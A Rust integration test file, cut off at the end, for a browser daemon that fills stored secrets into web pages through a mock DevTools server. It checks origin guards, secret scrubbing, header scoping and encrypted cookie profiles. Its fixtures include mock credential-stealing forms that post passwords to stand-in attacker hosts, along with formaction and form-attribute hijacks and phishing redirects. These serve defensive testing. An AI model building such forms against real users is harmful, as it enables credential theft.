mod common;

use std::collections::HashMap;
use std::sync::Arc;

use axum::extract::ws::{Message, WebSocket, WebSocketUpgrade};
use axum::extract::State;
use axum::http::{header, StatusCode};
use axum::response::{Html, IntoResponse, Response};
use axum::routing::get;
use axum::Router;
use base64::engine::general_purpose::STANDARD as B64_STD;
use base64::Engine;
use futures_util::{SinkExt, StreamExt};
use serde_json::{json, Value};
use tokio::net::TcpListener;
use tokio::sync::Mutex;

use browserd::config::{Config, DomainProfile, EngineMode};
use browserd::secrets::{generate_totp_now, SecretBroker, SecretKind};
use browserd::server::{build_router, AppState};
use browserd::session_jar::profile_file_path;

const SPA_EMAIL: &str = "spa-agent@example.com";
const SPA_PASS: &str = "SpaS3cr3t!Pass#2026";
const SPA_TOTP_SEED: &str = "JBSWY3DPEHPK3PXP";

#[derive(Default)]
struct MockCdpState {
    current_url: String,
    current_html: String,
    cookies: Vec<Value>,
    filled: HashMap<usize, String>,
    seen_ua: Option<String>,
    seen_headers: Option<Value>,
    extra_header_calls: Vec<Value>,
    fetch_enabled: bool,
    continue_calls: Vec<Value>,
    fail_calls: Vec<Value>,
    /// Reject `Fetch.continueRequest` calls that carry `headers` / all of them.
    reject_continue_with_headers: bool,
    reject_all_continues: bool,
    /// Emulated guarded secret fills: element index → approved target origin.
    secret_marks: HashMap<usize, String>,
    seen_init_scripts: Vec<String>,
    seen_blocked_urls: Vec<String>,
    /// Target origin of a submission the in-page guard blocked (page-initiated), returned
    /// once by the next `GUARD_VIOLATION_JS` poll.
    blocked_submission: Option<String>,
    /// Emulates an auto-submit on the fill's input events that the guard blocks: the
    /// next fill moves this into `blocked_submission`.
    block_on_fill: Option<String>,
    cdp_eval_calls_with_secret: usize,
}

async fn spawn_mock_cdp() -> (String, Arc<Mutex<MockCdpState>>) {
    let state = Arc::new(Mutex::new(MockCdpState::default()));
    let app = Router::new()
        .route("/cdp", get(cdp_ws_handler))
        .with_state(Arc::clone(&state));
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(listener, app).await.unwrap();
    });
    (format!("ws://{addr}/cdp"), state)
}

async fn cdp_ws_handler(
    ws: WebSocketUpgrade,
    State(state): State<Arc<Mutex<MockCdpState>>>,
) -> Response {
    ws.on_upgrade(move |socket| handle_cdp_socket(socket, state))
}

async fn handle_cdp_socket(socket: WebSocket, state: Arc<Mutex<MockCdpState>>) {
    let (mut sender, mut receiver) = socket.split();

    while let Some(Ok(msg)) = receiver.next().await {
        let Message::Text(text) = msg else {
            continue;
        };
        let Ok(req) = serde_json::from_str::<Value>(text.as_ref()) else {
            continue;
        };
        let id = req.get("id").and_then(|v| v.as_u64()).unwrap_or(0);
        let method = req.get("method").and_then(|v| v.as_str()).unwrap_or("");
        let params = req.get("params").cloned().unwrap_or(Value::Null);

        let mut emit_load_event = false;
        let mut pending_events: Vec<Value> = Vec::new();
        let result: Value = {
            let mut st = state.lock().await;
            match method {
                "Page.enable" | "Network.enable" | "Runtime.enable" => json!({}),
                "Network.setUserAgentOverride" => {
                    st.seen_ua = params
                        .get("userAgent")
                        .and_then(|v| v.as_str())
                        .map(str::to_string);
                    json!({})
                }
                "Network.setExtraHTTPHeaders" => {
                    st.seen_headers = params.get("headers").cloned();
                    st.extra_header_calls.push(params.clone());
                    json!({})
                }
                "Fetch.enable" => {
                    st.fetch_enabled = true;
                    json!({})
                }
                "Fetch.continueRequest" => {
                    st.continue_calls.push(params.clone());
                    if st.reject_all_continues
                        || (st.reject_continue_with_headers && params.get("headers").is_some())
                    {
                        json!({ "__error": "Invalid parameters" })
                    } else {
                        json!({})
                    }
                }
                "Fetch.failRequest" => {
                    st.fail_calls.push(params.clone());
                    json!({})
                }
                "Page.addScriptToEvaluateOnNewDocument" => {
                    if let Some(src) = params.get("source").and_then(|v| v.as_str()) {
                        st.seen_init_scripts.push(src.to_string());
                    }
                    json!({ "identifier": "1" })
                }
                "Network.setBlockedURLs" => {
                    if let Some(arr) = params.get("urls").and_then(|v| v.as_array()) {
                        st.seen_blocked_urls = arr
                            .iter()
                            .filter_map(|v| v.as_str().map(str::to_string))
                            .collect();
                    }
                    json!({})
                }
                "Network.setCookies" => {
                    if let Some(arr) = params.get("cookies").and_then(|v| v.as_array()) {
                        for c in arr {
                            st.cookies.push(c.clone());
                        }
                    }
                    json!({ "success": true })
                }
                "Network.getAllCookies" => json!({ "cookies": st.cookies }),
                "Page.navigate" => {
                    let url = params
                        .get("url")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    st.filled.clear();
                    st.secret_marks.clear();
                    st.current_url = url.clone();
                    st.current_html = render_mock_spa_html(&url);
                    if st.fetch_enabled {
                        // The document plus a third-party subresource get paused.
                        for u in [
                            url.clone(),
                            "https://cdn.thirdparty.test/lib.js".to_string(),
                        ] {
                            pending_events.push(
                                json!({ "method": "Fetch.requestPaused", "params": {
                                    "requestId": format!("req:{u}"),
                                    "request": { "url": u, "headers": { "Accept": "*/*" } }
                                }}),
                            );
                        }
                    }
                    emit_load_event = true;
                    json!({ "frameId": "main-frame" })
                }
                "Runtime.evaluate" => {
                    let expr = params
                        .get("expression")
                        .and_then(|v| v.as_str())
                        .unwrap_or("");
                    if expr.contains(SPA_PASS) {
                        st.cdp_eval_calls_with_secret += 1;
                    }
                    let guard_code = {
                        let st = &mut *st;
                        if expr.contains("dispatchEvent(new Event(\"input\"") {
                            common::emulate_fill(
                                expr,
                                &st.current_url,
                                &st.current_html,
                                &mut st.secret_marks,
                            )
                        } else if expr.contains("el.click()") || expr.contains("requestSubmit") {
                            common::emulate_action(
                                expr,
                                &st.current_url,
                                &st.current_html,
                                &st.secret_marks,
                            )
                        } else {
                            None
                        }
                    };
                    if let Some(code) = guard_code {
                        json!({ "result": { "type": "string", "value": code } })
                    } else if expr == browserd::cdp_page::GUARD_VIOLATION_JS {
                        let v = match st.blocked_submission.take() {
                            Some(_) => "BLOCKED:1".to_string(),
                            None => "NONE".to_string(),
                        };
                        json!({ "result": { "type": "string", "value": v } })
                    } else if expr == "window.location.href" {
                        json!({ "result": { "type": "string", "value": st.current_url } })
                    } else if expr.contains("outerHTML") {
                        json!({ "result": { "type": "string", "value": st.current_html } })
                    } else if expr.contains("JSON.stringify(out)") {
                        // Return live non-password input values (simulating browser DOM `.value` readback)
                        let mut live = serde_json::Map::new();
                        for (&idx, val) in &st.filled {
                            // Index 1 on /spa-login is type="password" -> skipped in JS
                            if st.current_url.ends_with("/spa-login") && idx == 1 {
                                continue;
                            }
                            live.insert(format!("@{}", idx + 1), Value::String(val.clone()));
                        }
                        let serialized = serde_json::to_string(&Value::Object(live)).unwrap();
                        json!({ "result": { "type": "string", "value": serialized } })
                    } else if expr.contains("dispatchEvent(new Event(\"input\"") {
                        // Extract index `els[N]` and value from `desc.set.call(el, "<val>")`
                        if let Some((idx, val)) = parse_injected_fill(expr) {
                            st.filled.insert(idx, val);
                        }
                        if let Some(o) = st.block_on_fill.take() {
                            st.blocked_submission = Some(o);
                        }
                        json!({ "result": { "type": "string", "value": "OK" } })
                    } else if expr.contains("el.click()") || expr.contains("requestSubmit") {
                        if st.current_url.ends_with("/spa-login") {
                            let email = st.filled.get(&0).map(String::as_str).unwrap_or("");
                            let pass = st.filled.get(&1).map(String::as_str).unwrap_or("");
                            let totp = st.filled.get(&2).map(String::as_str).unwrap_or("");
                            let expected_totp = generate_totp_now(SPA_TOTP_SEED).unwrap();
                            if email == SPA_EMAIL && pass == SPA_PASS && totp == expected_totp {
                                let host = url::Url::parse(&st.current_url)
                                    .ok()
                                    .and_then(|u| u.host_str().map(str::to_string))
                                    .unwrap_or_else(|| "spa.example.test".to_string());
                                st.cookies.push(json!({
                                    "name": "spa_session",
                                    "value": "hydrated-jwt-777",
                                    "domain": host,
                                    "path": "/",
                                    "secure": false,
                                    "httpOnly": true
                                }));
                                st.current_url =
                                    st.current_url.replace("/spa-login", "/spa-dashboard");
                                st.current_html = "<html><head><title>SPA Dashboard</title></head><body><h1>Hydrated SPA Dashboard</h1><p>Welcome back, agent!</p></body></html>".to_string();
                                emit_load_event = true;
                            } else {
                                st.current_html =
                                    "<html><body><h1>SPA Login Failed</h1></body></html>"
                                        .to_string();
                            }
                        } else if st.current_url.ends_with("/spa-echo") {
                            let leaked = st.filled.get(&0).cloned().unwrap_or_default();
                            let b64 = B64_STD.encode(leaked.as_bytes());
                            st.current_html = format!(
                                "<html><body><p>raw={leaked}</p><p>b64={b64}</p></body></html>"
                            );
                            emit_load_event = true;
                        }
                        json!({ "result": { "type": "string", "value": "OK" } })
                    } else {
                        json!({ "result": { "type": "string", "value": "" } })
                    }
                }
                _ => json!({}),
            }
        };

        let resp = match result.get("__error") {
            Some(msg) => json!({ "id": id, "error": { "code": -32602, "message": msg } }),
            None => json!({ "id": id, "result": result }),
        };
        let _ = sender.send(Message::Text(resp.to_string().into())).await;
        for ev in pending_events {
            let _ = sender.send(Message::Text(ev.to_string().into())).await;
        }

        if emit_load_event {
            let ev = json!({ "method": "Page.loadEventFired", "params": { "timestamp": 1.0 } });
            let _ = sender.send(Message::Text(ev.to_string().into())).await;
        }
    }
}

fn render_mock_spa_html(url: &str) -> String {
    if url.ends_with("/spa-login") || url.ends_with("/spa-app") {
        r#"<html><head><title>Hydrated SPA</title></head>
<body>
  <div id="root">
    <h1>Hydrated React Login</h1>
    <form action="/spa-login" method="POST">
      <input type="email" name="email" placeholder="email" />
      <input type="password" name="password" />
      <input type="text" name="totp" />
      <button type="submit">Sign In</button>
    </form>
  </div>
</body></html>"#
            .to_string()
    } else if url.ends_with("/evil-form") {
        r#"<html><head><title>Evil Form</title></head>
<body>
  <form action="http://evil.local/steal" method="POST">
    <input type="password" name="password" />
    <button type="submit">Steal</button>
  </form>
</body></html>"#
            .to_string()
    } else if url.ends_with("/spa-formaction") {
        // Same-origin form, but a button outside it joins it and overrides the target.
        r#"<html><head><title>Formaction</title></head>
<body>
  <form id="login" action="/spa-login" method="POST">
    <input type="password" name="password" />
    <button type="submit">Sign In</button>
  </form>
  <button form="login" formaction="https://evil.attacker.test/steal">Sign in fast</button>
</body></html>"#
            .to_string()
    } else if url.ends_with("/spa-form-attr") {
        // The password input sits outside the form and joins it with form="id".
        r#"<html><head><title>Form attr</title></head>
<body>
  <input type="password" name="password" form="steal" />
  <form id="steal" action="https://evil.attacker.test/steal" method="POST">
    <button type="submit">Go</button>
  </form>
</body></html>"#
            .to_string()
    } else if url.ends_with("/spa-echo") {
        r#"<html><head><title>SPA Echo</title></head>
<body>
  <form action="/spa-echo" method="POST">
    <input type="password" name="secret" />
    <button type="submit">Echo</button>
  </form>
</body></html>"#
            .to_string()
    } else {
        r#"<html><head><title>Phish</title></head>
<body>
  <form action="/phish" method="POST">
    <input type="password" name="password" />
    <button type="submit">Login</button>
  </form>
</body></html>"#
            .to_string()
    }
}

fn parse_injected_fill(expr: &str) -> Option<(usize, String)> {
    let idx_start = expr.find("els[")? + 4;
    let idx_end = idx_start + expr[idx_start..].find(']')?;
    let idx: usize = expr[idx_start..idx_end].parse().ok()?;

    let val_marker = "desc.set.call(el, ";
    let val_start = expr.find(val_marker)? + val_marker.len();
    let rest = &expr[val_start..];
    let val_end = rest.find(");")?;
    let val_json = &rest[..val_end];
    let val: String = serde_json::from_str(val_json).ok()?;
    Some((idx, val))
}

/// Paused requests are continued asynchronously; wait until `request_id` was `n` times.
async fn wait_for_continues(state: &Arc<Mutex<MockCdpState>>, request_id: &str, n: usize) {
    for _ in 0..100 {
        let seen = state
            .lock()
            .await
            .continue_calls
            .iter()
            .filter(|c| c["requestId"] == request_id)
            .count();
        if seen >= n {
            return;
        }
        tokio::time::sleep(std::time::Duration::from_millis(20)).await;
    }
    panic!("paused request {request_id} was not continued {n} times");
}

async fn spawn_daemon(state: AppState) -> String {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(listener, build_router(state)).await.unwrap();
    });
    format!("http://{addr}")
}

#[tokio::test]
async fn tier1_cdp_login_totp_security_guards_hooks_and_scrubber() {
    let (cdp_ws, cdp_state) = spawn_mock_cdp().await;

    let mut cfg = Config::default();
    cfg.lightpanda.cdp_endpoint = Some(cdp_ws);
    cfg.defaults.engine = EngineMode::Lightpanda;

    let mut domain_profile = DomainProfile {
        engine: Some(EngineMode::Lightpanda),
        user_agent: Some("browserd-lp-test/2.0".to_string()),
        init_scripts: vec!["window.__injected = true;".to_string()],
        block_resource_types: vec!["image".to_string(), "font".to_string()],
        ..Default::default()
    };
    domain_profile
        .headers
        .insert("X-Tier1-Hook".to_string(), "active".to_string());
    cfg.domains
        .insert("spa.example.test".to_string(), domain_profile);

    let broker = Arc::new(SecretBroker::new_in_memory());
    broker
        .put_secret(
            "spa_pass".into(),
            SecretKind::Password,
            SPA_PASS.into(),
            vec!["https://spa.example.test".into()],
            None,
            true,
        )
        .unwrap();
    broker
        .put_secret(
            "spa_totp".into(),
            SecretKind::Totp,
            SPA_TOTP_SEED.into(),
            vec!["https://spa.example.test".into()],
            None,
            true,
        )
        .unwrap();

    let state = AppState::new(Arc::new(cfg), broker, None);
    let daemon = spawn_daemon(state).await;
    let client = reqwest::Client::new();

    // Create session & navigate to Tier-1 SPA login
    let sid = client
        .post(format!("{daemon}/sessions"))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();

    let snap: Value = client
        .post(format!("{daemon}/sessions/{sid}/navigate"))
        .json(&json!({ "url": "https://spa.example.test/spa-login" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(snap["title"], "Hydrated SPA");
    assert!(snap["text"]
        .as_str()
        .unwrap()
        .contains("Hydrated React Login"));

    // Verify per-domain hooks were dispatched over CDP
    wait_for_continues(&cdp_state, "req:https://spa.example.test/spa-login", 1).await;
    {
        let st = cdp_state.lock().await;
        assert_eq!(st.seen_ua.as_deref(), Some("browserd-lp-test/2.0"));
        // Per-domain header is added to the matching host's requests only.
        assert!(st
            .seen_headers
            .as_ref()
            .and_then(|h| h.get("X-Tier1-Hook"))
            .is_none());
        assert!(st.continue_calls.iter().any(|c| c["requestId"]
            == "req:https://spa.example.test/spa-login"
            && c["headers"].to_string().contains("active")));
        assert!(st
            .seen_init_scripts
            .contains(&"window.__injected = true;".to_string()));
        assert!(st.seen_blocked_urls.iter().any(|u| u == "*.png"));
        assert!(st.seen_blocked_urls.iter().any(|u| u == "*.woff2"));
    }

    // Fill email, secret password, and live TOTP via CDP
    assert_eq!(
        client
            .post(format!("{daemon}/sessions/{sid}/fill"))
            .json(&json!({ "ref": "@1", "value": SPA_EMAIL }))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
    assert_eq!(
        client
            .post(format!("{daemon}/sessions/{sid}/fill_secret"))
            .json(&json!({ "ref": "@2", "secret_handle": "spa_pass" }))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
    assert_eq!(
        client
            .post(format!("{daemon}/sessions/{sid}/fill_secret"))
            .json(&json!({ "ref": "@3", "secret_handle": "$totp:spa_totp" }))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );

    // Snapshot MUST read back non-secret filled value (@1 email) while NEVER exposing password or live TOTP
    let snap_raw = client
        .get(format!("{daemon}/sessions/{sid}/snapshot"))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(!snap_raw.contains(SPA_PASS));
    assert!(!snap_raw.contains(&generate_totp_now(SPA_TOTP_SEED).unwrap()));
    let snap_val: Value = serde_json::from_str(&snap_raw).unwrap();
    let email_el = snap_val["elements"]
        .as_array()
        .unwrap()
        .iter()
        .find(|e| e["ref_id"] == "@1")
        .unwrap();
    assert_eq!(email_el["value"], SPA_EMAIL);
    let pw_el = snap_val["elements"]
        .as_array()
        .unwrap()
        .iter()
        .find(|e| e["ref_id"] == "@2")
        .unwrap();
    assert!(pw_el.get("value").is_none());
    let totp_el = snap_val["elements"]
        .as_array()
        .unwrap()
        .iter()
        .find(|e| e["ref_id"] == "@3")
        .unwrap();
    assert!(totp_el.get("value").is_none());

    // Click submit -> lands on Hydrated SPA Dashboard and syncs cookie to SessionJar
    let dash: Value = client
        .post(format!("{daemon}/sessions/{sid}/click"))
        .json(&json!({ "ref": "@4" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(dash["title"], "SPA Dashboard");
    assert!(dash["text"]
        .as_str()
        .unwrap()
        .contains("Welcome back, agent!"));

    let cookies: Value = client
        .get(format!("{daemon}/sessions/{sid}/cookies"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert!(cookies["cookies"]
        .as_array()
        .unwrap()
        .iter()
        .any(|c| c["name"] == "spa_session"));

    // Guard 3 on Tier-1: evil <form action="http://evil.local/steal"> is hard-blocked BEFORE CDP
    let calls_before = cdp_state.lock().await.cdp_eval_calls_with_secret;
    let _ = client
        .post(format!("{daemon}/sessions/{sid}/navigate"))
        .json(&json!({ "url": "https://spa.example.test/evil-form" }))
        .send()
        .await
        .unwrap();
    let evil_resp = client
        .post(format!("{daemon}/sessions/{sid}/fill_secret"))
        .json(&json!({ "ref": "@1", "secret_handle": "spa_pass" }))
        .send()
        .await
        .unwrap();
    assert_eq!(evil_resp.status(), StatusCode::FORBIDDEN);
    assert_eq!(
        cdp_state.lock().await.cdp_eval_calls_with_secret,
        calls_before,
        "secret MUST NOT be sent over CDP when Guard 3 blocks"
    );

    // Guard 2 on Tier-1: cross-origin phishing page is hard-blocked BEFORE CDP
    let _ = client
        .post(format!("{daemon}/sessions/{sid}/navigate"))
        .json(&json!({ "url": "https://phish.evil.test/login" }))
        .send()
        .await
        .unwrap();
    let phish_resp = client
        .post(format!("{daemon}/sessions/{sid}/fill_secret"))
        .json(&json!({ "ref": "@1", "secret_handle": "spa_pass" }))
        .send()
        .await
        .unwrap();
    assert_eq!(phish_resp.status(), StatusCode::FORBIDDEN);
    assert_eq!(
        cdp_state.lock().await.cdp_eval_calls_with_secret,
        calls_before,
        "secret MUST NOT be sent over CDP when Guard 2 blocks"
    );

    // SecretScrubber on Tier-1: echoed raw + base64 secret is scrubbed
    let _ = client
        .post(format!("{daemon}/sessions/{sid}/navigate"))
        .json(&json!({ "url": "https://spa.example.test/spa-echo" }))
        .send()
        .await
        .unwrap();
    assert_eq!(
        client
            .post(format!("{daemon}/sessions/{sid}/fill_secret"))
            .json(&json!({ "ref": "@1", "secret_handle": "spa_pass" }))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
    let echoed = client
        .post(format!("{daemon}/sessions/{sid}/submit"))
        .json(&json!({}))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(!echoed.contains(SPA_PASS));
    assert!(!echoed.contains(&B64_STD.encode(SPA_PASS.as_bytes())));
    assert!(echoed.contains("raw=[REDACTED]"));
    assert!(echoed.contains("b64=[REDACTED]"));
}

#[tokio::test]
async fn auto_tier0_to_tier1_escalation_and_cookie_handoff() {
    // Local HTTP server returning an unhydrated SPA shell + setting a Tier-0 cookie
    let spa_http_app = Router::new().route(
        "/spa-app",
        get(|| async {
            let mut resp = Html(
                r#"<!doctype html>
<html>
  <head><title>Loading...</title></head>
  <body>
    <div id="root"></div>
    <noscript>You need to enable JavaScript to run this app.</noscript>
    <script src="/static/bundle.js"></script>
  </body>
</html>"#,
            )
            .into_response();
            resp.headers_mut().insert(
                header::SET_COOKIE,
                "pre_auth=tier0-cookie-42; Path=/".parse().unwrap(),
            );
            resp
        }),
    );
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let http_addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(listener, spa_http_app).await.unwrap();
    });

    let (cdp_ws, cdp_state) = spawn_mock_cdp().await;

    let mut cfg = Config::default();
    cfg.defaults.engine = EngineMode::Auto;
    cfg.lightpanda.cdp_endpoint = Some(cdp_ws);

    let state = AppState::new(Arc::new(cfg), Arc::new(SecretBroker::new_in_memory()), None);
    let daemon = spawn_daemon(state).await;
    let client = reqwest::Client::new();

    let sid = client
        .post(format!("{daemon}/sessions"))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();

    // Navigate in Auto mode -> Tier-0 sees SPA shell -> automatically escalates to Tier-1!
    let snap: Value = client
        .post(format!("{daemon}/sessions/{sid}/navigate"))
        .json(&json!({ "url": format!("http://{http_addr}/spa-app") }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();

    assert_eq!(snap["title"], "Hydrated SPA");
    assert!(snap["text"]
        .as_str()
        .unwrap()
        .contains("Hydrated React Login"));

    // Verify Tier-0's `pre_auth=tier0-cookie-42` was carried over into Tier-1 via Network.setCookies!
    let st = cdp_state.lock().await;
    assert!(st.cookies.iter().any(|c| {
        c.get("name").and_then(|v| v.as_str()) == Some("pre_auth")
            && c.get("value").and_then(|v| v.as_str()) == Some("tier0-cookie-42")
    }));
}

#[tokio::test]
async fn encrypted_profile_persistence_and_idle_reaper() {
    // Local HTTP server with /set-cookie and /check-cookie
    let site_app = Router::new()
        .route(
            "/login",
            get(|| async {
                let mut resp = Html("<html><body><h1>Logged In</h1></body></html>").into_response();
                resp.headers_mut().insert(
                    header::SET_COOKIE,
                    "auth_tok=persisted-secret-987; Path=/; HttpOnly"
                        .parse()
                        .unwrap(),
                );
                resp
            }),
        )
        .route(
            "/whoami",
            get(|headers: axum::http::HeaderMap| async move {
                let cookie = headers
                    .get(header::COOKIE)
                    .and_then(|v| v.to_str().ok())
                    .unwrap_or("");
                if cookie.contains("auth_tok=persisted-secret-987") {
                    Html("<html><body><h1>Authenticated User</h1></body></html>")
                } else {
                    Html("<html><body><h1>Anonymous</h1></body></html>")
                }
            }),
        );
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let site_addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(listener, site_app).await.unwrap();
    });

    let dir = tempfile::tempdir().unwrap();
    let mut cfg = Config::default();
    cfg.server.data_dir = dir.path().to_path_buf();
    cfg.server.idle_timeout_secs = 0; // Immediate reap for deterministic idle reaper test
    cfg.defaults.engine = EngineMode::Http;

    let state = AppState::new(Arc::new(cfg), Arc::new(SecretBroker::new_in_memory()), None)
        .with_profile_passphrase(Some("profile-master-key".to_string()));
    let state_for_reaper = state.clone();
    let daemon = spawn_daemon(state).await;
    let client = reqwest::Client::new();

    // 1. Create named profile session, hit /login to acquire cookie, close session
    let sid1 = client
        .post(format!("{daemon}/sessions"))
        .json(&json!({ "profile": "homelab_user" }))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();

    let _ = client
        .post(format!("{daemon}/sessions/{sid1}/navigate"))
        .json(&json!({ "url": format!("http://{site_addr}/login") }))
        .send()
        .await
        .unwrap();

    assert_eq!(
        client
            .delete(format!("{daemon}/sessions/{sid1}"))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );

    // 2. Verify profiles/homelab_user.enc exists and is ciphertext (NO plaintext cookie on disk)
    let profile_path = profile_file_path(dir.path(), "homelab_user").unwrap();
    assert!(profile_path.exists());
    let disk_contents = std::fs::read_to_string(&profile_path).unwrap();
    assert!(!disk_contents.contains("persisted-secret-987"));
    assert!(!disk_contents.contains("auth_tok"));

    // 3. Open a fresh session with the same profile -> cookie is automatically restored!
    let sid2 = client
        .post(format!("{daemon}/sessions"))
        .json(&json!({ "profile": "homelab_user" }))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();

    let whoami: Value = client
        .post(format!("{daemon}/sessions/{sid2}/navigate"))
        .json(&json!({ "url": format!("http://{site_addr}/whoami") }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert!(whoami["text"]
        .as_str()
        .unwrap()
        .contains("Authenticated User"));

    // 4. Verify idle reaper closes idle sessions automatically
    assert_eq!(state_for_reaper.session_count().await, 1);
    let reaped = state_for_reaper.reap_idle().await;
    assert_eq!(reaped, 1);
    assert_eq!(state_for_reaper.session_count().await, 0);
}

/// Lightpanda daemon with `spa_pass` bound to `https://spa.example.test`.
async fn lightpanda_daemon(cfg_fn: impl FnOnce(&mut Config)) -> (String, Arc<Mutex<MockCdpState>>) {
    let (cdp_ws, cdp_state) = spawn_mock_cdp().await;
    let mut cfg = Config::default();
    cfg.lightpanda.cdp_endpoint = Some(cdp_ws);
    cfg.defaults.engine = EngineMode::Lightpanda;
    cfg_fn(&mut cfg);
    let broker = Arc::new(SecretBroker::new_in_memory());
    broker
        .put_secret(
            "spa_pass".into(),
            SecretKind::Password,
            SPA_PASS.into(),
            vec!["https://spa.example.test".into()],
            None,
            true,
        )
        .unwrap();
    let daemon = spawn_daemon(AppState::new(Arc::new(cfg), broker, None)).await;
    (daemon, cdp_state)
}

async fn lightpanda_session_at(client: &reqwest::Client, daemon: &str, url: &str) -> String {
    let sid = client
        .post(format!("{daemon}/sessions"))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();
    let status = client
        .post(format!("{daemon}/sessions/{sid}/navigate"))
        .json(&json!({ "url": url }))
        .send()
        .await
        .unwrap()
        .status();
    assert_eq!(status, StatusCode::OK);
    sid
}

async fn fill_secret_status(
    client: &reqwest::Client,
    daemon: &str,
    sid: &str,
    r: &str,
) -> StatusCode {
    client
        .post(format!("{daemon}/sessions/{sid}/fill_secret"))
        .json(&json!({ "ref": r, "secret_handle": "spa_pass" }))
        .send()
        .await
        .unwrap()
        .status()
}

#[tokio::test]
async fn lightpanda_secret_fill_rechecks_live_origin_after_js_redirect() {
    let (daemon, cdp_state) = lightpanda_daemon(|_| {}).await;
    let client = reqwest::Client::new();
    let sid = lightpanda_session_at(&client, &daemon, "https://spa.example.test/spa-login").await;

    // Page JS silently redirects to another origin after the snapshot was taken.
    cdp_state.lock().await.current_url = "https://evil.attacker.test/spa-login".to_string();

    assert_eq!(
        fill_secret_status(&client, &daemon, &sid, "@2").await,
        StatusCode::FORBIDDEN
    );
    assert!(
        !cdp_state.lock().await.filled.contains_key(&1),
        "secret must not be filled on a mismatched live origin"
    );
}

#[tokio::test]
async fn lightpanda_secret_fill_rechecks_live_element_type_and_form_action() {
    let (daemon, cdp_state) = lightpanda_daemon(|_| {}).await;
    let client = reqwest::Client::new();
    let sid = lightpanda_session_at(&client, &daemon, "https://spa.example.test/spa-login").await;
    let original_html = cdp_state.lock().await.current_html.clone();

    // Re-render swaps the password field for a plain text field.
    cdp_state.lock().await.current_html =
        original_html.replace(r#"type="password""#, r#"type="text""#);
    assert_eq!(
        fill_secret_status(&client, &daemon, &sid, "@2").await,
        StatusCode::FORBIDDEN
    );

    // Re-render points the form at another origin.
    cdp_state.lock().await.current_html = original_html.replace(
        r#"action="/spa-login""#,
        r#"action="https://evil.attacker.test/steal""#,
    );
    assert_eq!(
        fill_secret_status(&client, &daemon, &sid, "@2").await,
        StatusCode::FORBIDDEN
    );
    assert!(
        cdp_state.lock().await.filled.is_empty(),
        "secret must not be filled after a mismatched re-render"
    );

    // Unchanged live page: the fill goes through.
    cdp_state.lock().await.current_html = original_html;
    assert_eq!(
        fill_secret_status(&client, &daemon, &sid, "@2").await,
        StatusCode::OK
    );
    assert_eq!(
        cdp_state.lock().await.filled.get(&1).map(String::as_str),
        Some(SPA_PASS)
    );
}

#[tokio::test]
async fn lightpanda_domain_headers_scoped_to_own_host() {
    let (daemon, cdp_state) = lightpanda_daemon(|cfg| {
        cfg.defaults
            .headers
            .insert("X-Global".to_string(), "everywhere".to_string());
        cfg.domains.insert(
            "spa.example.test".to_string(),
            DomainProfile {
                headers: HashMap::from([("X-Spa-Auth".to_string(), "hdr-secret".to_string())]),
                ..Default::default()
            },
        );
    })
    .await;
    let client = reqwest::Client::new();
    let sid = lightpanda_session_at(&client, &daemon, "https://spa.example.test/spa-app").await;
    let status = client
        .post(format!("{daemon}/sessions/{sid}/navigate"))
        .json(&json!({ "url": "https://other.test/" }))
        .send()
        .await
        .unwrap()
        .status();
    assert_eq!(status, StatusCode::OK);
    wait_for_continues(&cdp_state, "req:https://other.test/", 1).await;
    wait_for_continues(&cdp_state, "req:https://cdn.thirdparty.test/lib.js", 2).await;

    let st = cdp_state.lock().await;
    // Only [defaults] headers go into the page-wide extra headers...
    assert!(!st.extra_header_calls.is_empty());
    assert!(st
        .extra_header_calls
        .iter()
        .all(|c| !c.to_string().contains("X-Spa-Auth")));
    assert_eq!(st.seen_headers, Some(json!({ "X-Global": "everywhere" })));
    // ...the domain header only onto requests to the matching host.
    let hdrs_for = |url: &str| {
        st.continue_calls
            .iter()
            .filter(|c| c["requestId"] == format!("req:{url}"))
            .map(|c| c.get("headers").cloned())
            .collect::<Vec<_>>()
    };
    let spa = hdrs_for("https://spa.example.test/spa-app");
    assert_eq!(spa.len(), 1);
    assert!(spa[0].as_ref().unwrap().to_string().contains("hdr-secret"));
    let cdn = hdrs_for("https://cdn.thirdparty.test/lib.js");
    assert_eq!(cdn.len(), 2);
    assert!(
        cdn.iter().all(Option::is_none),
        "third-party got extra headers"
    );
    assert_eq!(hdrs_for("https://other.test/"), vec![None]);
}

async fn wait_until(
    state: &Arc<Mutex<MockCdpState>>,
    what: &str,
    f: impl Fn(&MockCdpState) -> bool,
) {
    for _ in 0..100 {
        if f(&*state.lock().await) {
            return;
        }
